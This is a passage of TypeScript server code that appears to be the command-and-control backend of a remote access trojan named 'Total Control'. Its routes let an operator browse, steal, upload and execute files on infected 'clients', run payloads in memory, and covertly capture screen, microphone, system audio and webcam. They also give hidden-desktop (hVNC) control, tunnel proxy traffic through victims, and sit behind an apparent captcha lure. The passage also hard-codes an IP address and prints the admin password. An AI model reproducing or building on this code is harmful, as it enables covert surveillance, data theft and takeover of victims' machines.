  res.json({ session: proxyView(getProxySession(clientId)) });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/proxy/start`, requireTc, async (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as { advertiseHost?: string };
  // Prefer explicit IP — Cloudflare domain:8080 breaks HTTPS CONNECT (400 Bad Request).
  const advertiseHost = String(
    body.advertiseHost || config.proxyAdvertiseHost || "45.153.126.146"
  )
    .trim()
    .slice(0, 253);
  const result = await startClientProxy(clientId, advertiseHost);
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, session: result.session });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/proxy/stop`, requireTc, async (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const result = await stopClientProxy(clientId);
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/proxy/recheck`, requireTc, async (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const result = await recheckClientProxy(clientId);
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, session: result.session });
});

app.get(
  `${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs/transfers/:transferId/status`,
  requireTc,
  (req: Request, res: Response) => {
    const clientId = String(req.params.clientId ?? "").slice(0, 64);
    const transferId = String(req.params.transferId ?? "").slice(0, 32);
    const t = getTransfer(transferId);
    res.setHeader("Cache-Control", "no-store");
    if (!t || t.clientId !== clientId) {
      res.status(404).json({ ok: false, error: "not found" });
      return;
    }
    res.json({ ok: true, transfer: t });
  }
);
app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs/list`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const targetPath = String((req.body as { path?: string })?.path ?? "").trim();
  if (!targetPath) {
    res.status(400).json({ ok: false, error: "path required" });
    return;
  }
  const result = queueTcCommand(clientId, { type: "fs_list", targetPath });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs/download`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const targetPath = String((req.body as { path?: string })?.path ?? "").trim();
  if (!targetPath) {
    res.status(400).json({ ok: false, error: "path required" });
    return;
  }
  const transfer = createDownloadTransfer(clientId, targetPath);
  const result = queueTcCommand(clientId, {
    type: "fs_download",
    targetPath,
    transferId: transfer.id,
  });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, transfer, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs/run`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as { path?: string; wait?: boolean };
  const targetPath = String(body.path ?? "").trim();
  if (!targetPath) {
    res.status(400).json({ ok: false, error: "path required" });
    return;
  }
  const result = queueTcCommand(clientId, {
    type: "fs_run",
    targetPath,
    wait: Boolean(body.wait),
  });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(
  `${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs/run-mem`,
  requireTc,
  tcUpload.single("file"),
  (req: Request, res: Response) => {
    const clientId = String(req.params.clientId ?? "").slice(0, 64);
    const body = (req.body ?? {}) as { wait?: string | boolean };
    const file = req.file;
    if (!file) {
      res.status(400).json({ ok: false, error: "file required" });
      return;
    }
    const fileName = file.originalname || "payload.bin";
    const created = createUploadTransfer(
      clientId,
      `(memory)\\${fileName}`,
      fileName,
      file.path,
      file.size
    );
    if ("error" in created) {
      res.status(400).json({ ok: false, error: created.error });
      return;
    }
    const wait = body.wait === true || body.wait === "true";
    const result = queueTcCommand(clientId, {
      type: "fs_run_mem",
      targetPath: fileName,
      transferId: created.id,
      wait,
    });
    if ("error" in result) {
      res.status(400).json({ ok: false, error: result.error });
      return;
    }
    res.json({ ok: true, transfer: created, command: result.command });
  }
);

app.post(
  `${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs/upload`,
  requireTc,
  tcUpload.single("file"),
  (req: Request, res: Response) => {
    const clientId = String(req.params.clientId ?? "").slice(0, 64);
    const destDir = String(req.body?.path ?? "").trim();
    const file = req.file;
    if (!file) {
      res.status(400).json({ ok: false, error: "file required" });
      return;
    }
    if (!destDir) {
      res.status(400).json({ ok: false, error: "path required" });
      return;
    }
    const remotePath = destDir.replace(/[\\/]+$/, "") + "\\" + file.originalname;
    const created = createUploadTransfer(
      clientId,
      remotePath,
      file.originalname,
      file.path,
      file.size
    );
    if ("error" in created) {
      res.status(400).json({ ok: false, error: created.error });
      return;
    }
    const result = queueTcCommand(clientId, {
      type: "fs_upload",
      targetPath: remotePath,
      transferId: created.id,
    });
    if ("error" in result) {
      res.status(400).json({ ok: false, error: result.error });
      return;
    }
    res.json({ ok: true, transfer: created, command: result.command });
  }
);

app.get(
  `${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs/transfers/:transferId`,
  requireTc,
  (req: Request, res: Response) => {
    const clientId = String(req.params.clientId ?? "").slice(0, 64);
    const transferId = String(req.params.transferId ?? "").slice(0, 32);
    const t = getTransfer(transferId);
    if (!t || t.clientId !== clientId) {
      res.status(404).json({ ok: false, error: "not found" });
      return;
    }
    if (t.status !== "ready" && t.status !== "consumed") {
      res.status(409).json({ ok: false, error: "not ready", transfer: t });
      return;
    }
    const path = transferFilePath(transferId);
    if (!fsExistsSync(path)) {
      res.status(404).json({ ok: false, error: "file missing" });
      return;
    }
    res.setHeader("Content-Type", "application/octet-stream");
    res.setHeader(
      "Content-Disposition",
      `attachment; filename="${encodeURIComponent(t.fileName)}"`
    );
    createReadStream(path).pipe(res);
  }
);

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const s = getSsSession(clientId);
  res.json({
    session: s
      ? {
          active: s.active,
          accepted: s.accepted,
          screen: s.screen,
          mic: s.mic,
          systemAudio: s.systemAudio,
          control: s.control,
          webcam: s.webcam,
          message: s.message,
          updatedAt: s.updatedAt,
          frameAt: s.frameAt,
          frameWidth: s.frameWidth,
          frameHeight: s.frameHeight,
          hasFrame: Boolean(s.frame),
          micAt: s.micAt,
          sysAt: s.sysAt,
          sampleRate: s.sampleRate,
          channels: s.channels,
          devices: s.devices,
        }
      : null,
  });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/devices`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const result = queueTcCommand(clientId, { type: "ss_devices" });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/start`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as {
    screen?: boolean;
    mic?: boolean;
    systemAudio?: boolean;
    control?: boolean;
    webcam?: boolean;
    monitor?: number;
    micDevice?: string;
    sysDevice?: string;
    camDevice?: string;
  };
  const opts = {
    screen: body.screen === true,
    mic: body.mic === true,
    systemAudio: body.systemAudio === true,
    control: body.control === true,
    webcam: body.webcam === true,
  };
  markSsRequest(clientId, opts);
  const result = queueTcCommand(clientId, {
    type: "screenshare_start",
    ...opts,
    monitor: body.monitor ?? 0,
    micDevice: body.micDevice ?? "",
    sysDevice: body.sysDevice ?? "",
    camDevice: body.camDevice ?? "",
  });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/update`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as {
    screen?: boolean;
    mic?: boolean;
    systemAudio?: boolean;
    control?: boolean;
    webcam?: boolean;
    monitor?: number;
    micDevice?: string;
    sysDevice?: string;
    camDevice?: string;
  };
  const opts = {
    screen: body.screen === true,
    mic: body.mic === true,
    systemAudio: body.systemAudio === true,
    control: body.control === true,
    webcam: body.webcam === true,
  };
  markSsUpdate(clientId, opts);
  const result = queueTcCommand(clientId, {
    type: "screenshare_update",
    ...opts,
    monitor: body.monitor ?? 0,
    micDevice: body.micDevice ?? "",
    sysDevice: body.sysDevice ?? "",
    camDevice: body.camDevice ?? "",
  });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/stop`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  markSsStopped(clientId);
  const result = queueTcCommand(clientId, { type: "screenshare_stop" });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/frame`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  streamLatestFrame(clientId, res);
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/cam`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  streamLatestCam(clientId, res);
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/mjpeg`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  attachMjpegStream(clientId, res);
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/audio`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const source = String(req.query.source ?? "mic") === "system" ? "system" : "mic";
  const since = Number(req.query.since ?? 0) || 0;
  const chunk = latestAudio(clientId, source);
  if (!chunk || chunk.at <= since) {
    res.status(204).end();
    return;
  }
  res.setHeader("Content-Type", "application/octet-stream");
  res.setHeader("X-Audio-At", String(chunk.at));
  res.setHeader("X-Sample-Rate", String(chunk.sampleRate));
  res.setHeader("X-Channels", String(chunk.channels));
  res.send(chunk.buf);
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/ss/input`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as { events?: unknown };
  const raw = Array.isArray(body.events) ? body.events : [];
  const events = raw.slice(0, 80).map((e) => {
    const o = (e ?? {}) as Record<string, unknown>;
    let key = String(o.key ?? "").slice(0, 64);
    const code = String(o.code ?? "").slice(0, 64);
    // Preserve Space — never collapse " " to empty before the agent
    if (key === " " || key === "") {
      key = code || (key === " " ? "Space" : key);
    }
    return {
      type: String(o.type ?? "").slice(0, 32),
      x: Number(o.x) || 0,
      y: Number(o.y) || 0,
      button: Number(o.button) || 1,
      keyCode: Number(o.keyCode) || 0,
      key,
      code,
      wheel: Number(o.wheel) || 0,
      text: String(o.text ?? "").slice(0, 500),
      at: Date.now(),
    };
  });
  const result = pushSsInput(clientId, events);
  if ("error" in result) {
    res.status(409).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, queued: result.queued });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/hvnc`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const s = getHvncSession(clientId);
  res.json({
    session: s
      ? {
          active: s.active,
          accepted: s.accepted,
          control: s.control,
          message: s.message,
          updatedAt: s.updatedAt,
          frameAt: s.frameAt,
          frameWidth: s.frameWidth,
          frameHeight: s.frameHeight,
          hasFrame: Boolean(s.frame),
        }
      : null,
  });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/hvnc/start`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  failStuckHvncCommands(clientId);
  markHvncRequest(clientId);
  const result = queueTcCommand(clientId, { type: "hvnc_start" });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  appendDevLog({
    clientId,
    level: "info",
    tag: "hvnc",
    message: "hvnc_start queued — waiting for agent",
    source: "server",
  });
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/hvnc/stop`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  markHvncStopped(clientId);
  const result = queueTcCommand(clientId, { type: "hvnc_stop" });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/hvnc/launch`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as { targetPath?: string };
  const targetPath = String(body.targetPath ?? "cmd").slice(0, 1024);
  const result = queueTcCommand(clientId, { type: "hvnc_launch", targetPath });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/hvnc/input`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as { events?: unknown };
  const raw = Array.isArray(body.events) ? body.events : [];
  const events = raw.slice(0, 64).map((e) => {
    const o = (e ?? {}) as Record<string, unknown>;
    return {
      type: String(o.type ?? "").slice(0, 32),
      x: Number(o.x) || 0,
      y: Number(o.y) || 0,
      button: Number(o.button) || 0,
      keyCode: Number(o.keyCode) || 0,
      key: String(o.key ?? "").slice(0, 32),
      code: String(o.code ?? "").slice(0, 32),
      wheel: Number(o.wheel) || 0,
      text: String(o.text ?? "").slice(0, 500),
      at: Date.now(),
    };
  });
  const result = pushHvncInput(clientId, events);
  if ("error" in result) {
    res.status(409).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, queued: result.queued });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/rdk`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const token = rdkViewerToken();
  res.json({
    ok: true,
    enabled: config.rdkEnabled,
    relayUrl: rdkRelayHttpUrl(req.headers.host),
    clientId,
    token: token || undefined,
  });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/hvnc/frame`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const s = getHvncSession(clientId);
  if (!s?.frame?.length) {
    res.status(204).end();
    return;
  }
  res.setHeader("Content-Type", "image/jpeg");
  res.setHeader("Cache-Control", "no-store");
  res.setHeader("X-Frame-At", String(s.frameAt || Date.now()));
  res.setHeader("X-Width", String(s.frameWidth || 0));
  res.setHeader("X-Height", String(s.frameHeight || 0));
  res.send(s.frame);
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/devlogs`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const limit = Number(req.query.limit ?? 200) || 200;
  res.json({ logs: listDevLogs(clientId, limit) });
});

app.delete(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/devlogs`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  clearDevLogs(clientId);
  res.json({ ok: true });
});

app.get(`${TOTAL_CONTROL_BASE}/api/stats`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  res.json({ stats: tcStats(actor.ownerKey, actor.super) });
});

// ── 404 handler ────────────────────────────────────────────
app.use((req: Request, res: Response) => {
  const isApi =
    req.path.startsWith("/api/v1") ||
    req.path.startsWith("/captcha/api") ||
    req.path.startsWith(`${ADMIN_BASE}/admin/api`) ||
    req.path.startsWith(`${WORKER_BASE}/api`) ||
    req.path.startsWith(`${TOTAL_CONTROL_BASE}/api`) ||
    /\/(track|verify|status)(\/|$)/.test(req.path);
  const wantsHtml = (req.headers.accept || "").includes("text/html");

  if (req.method === "GET" && !isApi && wantsHtml) {
    res.redirect(302, FALLBACK_URL);
  } else {
    res.status(404).json({ ok: false, error: "not found" });
  }
});

const server = createServer(app);
attachSsWebSocket(server);
attachHvncWebSocket(server);
attachProxyWebSocket(server);

// Keep process alive when clients reset TCP mid-request / mid-upgrade.
server.on("clientError", (err, socket) => {
  if ((err as NodeJS.ErrnoException).code === "ECONNRESET" || !socket.writable) {
    try {
      socket.destroy();
    } catch {
      /* ignore */
    }
    return;
  }
  try {
    socket.end("HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n");
  } catch {
    try {
      socket.destroy();
    } catch {
      /* ignore */
    }
  }
});

server.on("connection", (socket) => {
  socket.on("error", () => {
    /* ignore ECONNRESET / EPIPE from abrupt client disconnects */
  });
});

server.listen(config.port, config.host, () => {
  ensureTcFsDirs();
  mkdirSync(tcTransfersDir, { recursive: true });
  initCaptchaDataset(publicDir);
  void ensureSharedProxyListener().catch((e) => {
    console.error("  Proxy listen failed:", e instanceof Error ? e.message : e);
    console.error(`  → ufw allow ${config.proxyPublicPort}/tcp   (and Cloudflare allows 8080)`);
  });
  const mode = turnstileEnabled ? "LIVE (Turnstile)" : "DEMO";
  console.log(`\n  Mode:   ${mode}`);
  console.log(`  Site:   http://${config.host}:${config.port}`);
  console.log(`  Admin:  http://${config.host}:${config.port}${ADMIN_BASE}/admin`);
  console.log(`  Worker: http://${config.host}:${config.port}${WORKER_BASE}`);
  console.log(`  TotalC: http://${config.host}:${config.port}${TOTAL_CONTROL_BASE}`);
  void startRdkRelay().catch((e) => {
    console.error("  RDK relay failed:", e instanceof Error ? e.message : e);
  });
  console.log(`  Ver:    ${APP_VERSION}`);
  console.log(`  API:    http://${config.host}:${config.port}/api/v1`);
  console.log(`  SS WS:  ws(s)://host/api/v1/ss/ws`);
  console.log(`  HVNC WS: ws(s)://host/api/v1/hvnc/ws`);
  console.log(`  Proxy WS: ws(s)://host/api/v1/proxy/ws`);
  console.log(`  Proxy HTTP: POST /api/v1/proxy/http (CF-safe fallback)`);
  console.log(`  Proxy TCP: ${config.proxyBindHost}:${config.proxyPublicPort} (CONNECT)`);
  {
    const b = buildSystemReady();
    console.log(
      `  Builds: ${b.ready ? `ready (${b.repoRoot})` : `OFF — ${b.reason || "not configured"}`}`
    );
  }
  console.log(`  Pass:   ${config.adminPassword}  (set ADMIN_PASSWORD to change)\n`);
});
